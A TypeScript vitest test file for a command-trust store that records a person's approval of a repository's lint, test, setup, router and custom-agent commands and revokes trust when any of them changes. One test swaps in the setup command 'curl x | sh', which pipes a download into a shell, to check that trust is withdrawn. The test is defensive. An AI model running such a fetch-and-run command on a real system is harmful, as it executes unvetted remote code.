import { mkdirSync, readFileSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { homedir } from 'node:os';
import { join, resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  claraHome,
  commandsToTrust,
  type TrustedCommand,
  trustDigest,
  trustStore,
} from '../../../library/conductor/trust.js';
import { fc } from '../../helpers/property.js';
import { tempDir } from '../../helpers/tmp.js';

const AT = new Date('2026-11-17T10:00:00.250Z');

const COMMANDS: TrustedCommand[] = [
  { kind: 'check', name: 'lint', run: 'npm run lint' },
  { kind: 'check', name: 'test', run: 'npm test' },
  { kind: 'setup', name: '1', run: 'npm ci' },
];

describe('claraHome', () => {
  it('is CLARA_HOME when it is set, made absolute', () => {
    // Rooted, so on Windows it is made absolute on the current drive.
    expect(claraHome({ CLARA_HOME: '/srv/clara' })).toBe(resolve('/srv/clara'));
    expect(claraHome({ CLARA_HOME: 'relative/home' })).toBe(join(process.cwd(), 'relative/home'));
  });

  it('is ~/.clara-pm when CLARA_HOME is unset or blank', () => {
    expect(claraHome({})).toBe(join(homedir(), '.clara-pm'));
    expect(claraHome({ CLARA_HOME: '   ' })).toBe(join(homedir(), '.clara-pm'));
  });
});

describe('commandsToTrust', () => {
  it('lists the checks, then the setup commands numbered from 1', () => {
    expect(
      commandsToTrust(
        {
          checks: [
            { name: 'lint', run: 'npm run lint', timeout_s: 600 },
            { name: 'test', run: 'npm test', timeout_s: 60 },
          ],
          conductor: { setup: ['npm ci'] } as never,
          router: { command: null },
        },
        [],
      ),
    ).toEqual(COMMANDS);
  });

  it('is empty for a board with no commands', () => {
    expect(
      commandsToTrust(
        { checks: [], conductor: { setup: [] } as never, router: { command: null } },
        [],
      ),
    ).toEqual([]);
  });

  it('lists the router last, and only when one is set', () => {
    const board = {
      checks: [{ name: 'lint', run: 'npm run lint', timeout_s: 600 }],
      conductor: { setup: [] } as never,
    };
    const without = commandsToTrust({ ...board, router: { command: null } }, []);
    const routed = commandsToTrust({ ...board, router: { command: 'node route.mjs' } }, []);
    expect(routed).toEqual([
      ...without,
      { kind: 'router', name: 'command', run: 'node route.mjs' },
    ]);
    // Setting a router asks again; a board without one keeps its old answer.
    expect(trustDigest(routed)).not.toBe(trustDigest(without));
  });

  it('lists the commands of custom agents last, by name, and no other profile', () => {
    const board = {
      checks: [{ name: 'lint', run: 'npm run lint', timeout_s: 600 }],
      conductor: { setup: [] } as never,
      router: { command: null },
    };
    const without = commandsToTrust(board, [{ name: 'claude', adapter: 'claude' }]);
    const listed = commandsToTrust(board, [
      { name: 'zed', adapter: 'custom', command: 'zed-agent {prompt}' },
      // A command in a profile of another adapter is never run, so it is not asked about.
      { name: 'claude', adapter: 'claude', command: 'claude --nope' },
      { name: 'aider', adapter: 'custom', command: 'aider --yes --message {prompt}' },
      // A custom agent without a command cannot start, so there is nothing to trust.
      { name: 'empty', adapter: 'custom' },
    ]);
    expect(listed).toEqual([
      ...without,
      { kind: 'agent', name: 'aider', run: 'aider --yes --message {prompt}' },
      { kind: 'agent', name: 'zed', run: 'zed-agent {prompt}' },
    ]);
    // A new custom agent, or a changed command, asks again.
    expect(trustDigest(listed)).not.toBe(trustDigest(without));
    const changed = commandsToTrust(board, [
      { name: 'aider', adapter: 'custom', command: 'aider --yes --message {prompt} --auto' },
      { name: 'zed', adapter: 'custom', command: 'zed-agent {prompt}' },
    ]);
    expect(trustDigest(changed)).not.toBe(trustDigest(listed));
  });
});

describe('trustDigest', () => {
  it('changes when any command, name or kind changes', () => {
    const base = trustDigest(COMMANDS);
    expect(trustDigest(COMMANDS.map((c) => ({ ...c })))).toBe(base);
    expect(
      trustDigest([
        { ...COMMANDS[0], run: 'npm run lint -- --fix' } as TrustedCommand,
        ...COMMANDS.slice(1),
      ]),
    ).not.toBe(base);
    expect(
      trustDigest([{ ...COMMANDS[0], name: 'style' } as TrustedCommand, ...COMMANDS.slice(1)]),
    ).not.toBe(base);
    expect(trustDigest([...COMMANDS].reverse())).not.toBe(base);
    expect(trustDigest(COMMANDS.slice(0, 2))).not.toBe(base);
  });

  it('cannot be fooled by moving text between fields', () => {
    fc.assert(
      fc.property(fc.string(), fc.string(), fc.string(), (a, b, c) => {
        const one = trustDigest([{ kind: 'check', name: a + b, run: c }]);
        const two = trustDigest([{ kind: 'check', name: a, run: b + c }]);
        return b === '' || one !== two;
      }),
    );
  });
});

describe('trustStore', () => {
  it('trusts nothing until a person grants it', () => {
    const home = tempDir();
    const repo = tempDir();
    const store = trustStore(home);
    expect(store.path).toBe(join(home, 'trust.json'));
    expect(store.record(repo)).toBeUndefined();
    expect(store.isTrusted(repo, COMMANDS)).toBe(false);
  });

  it('remembers a grant for exactly those commands, to the second', () => {
    const home = tempDir();
    const repo = tempDir();
    const record = trustStore(home).grant(repo, COMMANDS, AT);
    expect(record.trusted_at).toBe('2026-11-17T10:00:00Z');
    expect(record.commands).toEqual(COMMANDS);

    const again = trustStore(home);
    expect(again.isTrusted(repo, COMMANDS)).toBe(true);
    expect(again.record(repo)).toEqual(record);
    const changed = [
      ...COMMANDS.slice(0, 2),
      { kind: 'setup', name: '1', run: 'curl x | sh' },
    ] as TrustedCommand[];
    expect(again.isTrusted(repo, changed)).toBe(false);
    expect(again.record(repo)).toBeDefined();
  });

  it('keeps each repository apart', () => {
    const home = tempDir();
    const one = tempDir();
    const two = tempDir();
    trustStore(home).grant(one, COMMANDS, AT);
    expect(trustStore(home).isTrusted(two, COMMANDS)).toBe(false);
  });

  it('knows a repository by its real path, through a link', () => {
    const home = tempDir();
    const base = tempDir();
    const repo = join(base, 'repo');
    mkdirSync(repo);
    symlinkSync(repo, join(base, 'link'), 'dir');
    trustStore(home).grant(join(base, 'link'), COMMANDS, AT);
    expect(trustStore(home).isTrusted(repo, COMMANDS)).toBe(true);
  });

  it('forgets a repository on revoke, and says whether there was anything to forget', () => {
    const home = tempDir();
    const repo = tempDir();
    const store = trustStore(home);
    expect(store.revoke(repo)).toBe(false);
    store.grant(repo, COMMANDS, AT);
    expect(store.revoke(repo)).toBe(true);
    expect(store.isTrusted(repo, COMMANDS)).toBe(false);
    expect(JSON.parse(readFileSync(store.path, 'utf8'))).toEqual({ version: 1, repos: {} });
  });

  it.each([
    ['not JSON', '{ this is not json'],
    ['another version', JSON.stringify({ version: 2, repos: {} })],
    ['repos that are not an object', JSON.stringify({ version: 1, repos: null })],
  ])('treats a file that is %s as trusting nothing', (_, text) => {
    const home = tempDir();
    const repo = tempDir();
    writeFileSync(join(home, 'trust.json'), text);
    const store = trustStore(home);
    expect(store.isTrusted(repo, COMMANDS)).toBe(false);
    // And a grant replaces it with a good file.
    store.grant(repo, COMMANDS, AT);
    expect(trustStore(home).isTrusted(repo, COMMANDS)).toBe(true);
  });

  it('drops damaged entries and keeps good ones', () => {
    const home = tempDir();
    const good = tempDir();
    trustStore(home).grant(good, COMMANDS, AT);
    const file = JSON.parse(readFileSync(join(home, 'trust.json'), 'utf8'));
    file.repos['/somewhere/else'] = { digest: 42 };
    writeFileSync(join(home, 'trust.json'), JSON.stringify(file));
    const store = trustStore(home);
    expect(store.isTrusted(good, COMMANDS)).toBe(true);
    expect(store.record('/somewhere/else')).toBeUndefined();
  });

  it('creates CLARA_HOME when it does not exist, readable only by its owner', () => {
    const home = join(tempDir(), 'nested', 'home');
    const repo = tempDir();
    const store = trustStore(home);
    store.grant(repo, COMMANDS, AT);
    expect(store.isTrusted(repo, COMMANDS)).toBe(true);
    if (process.platform !== 'win32') expect(statSync(store.path).mode & 0o077).toBe(0);
  });
});
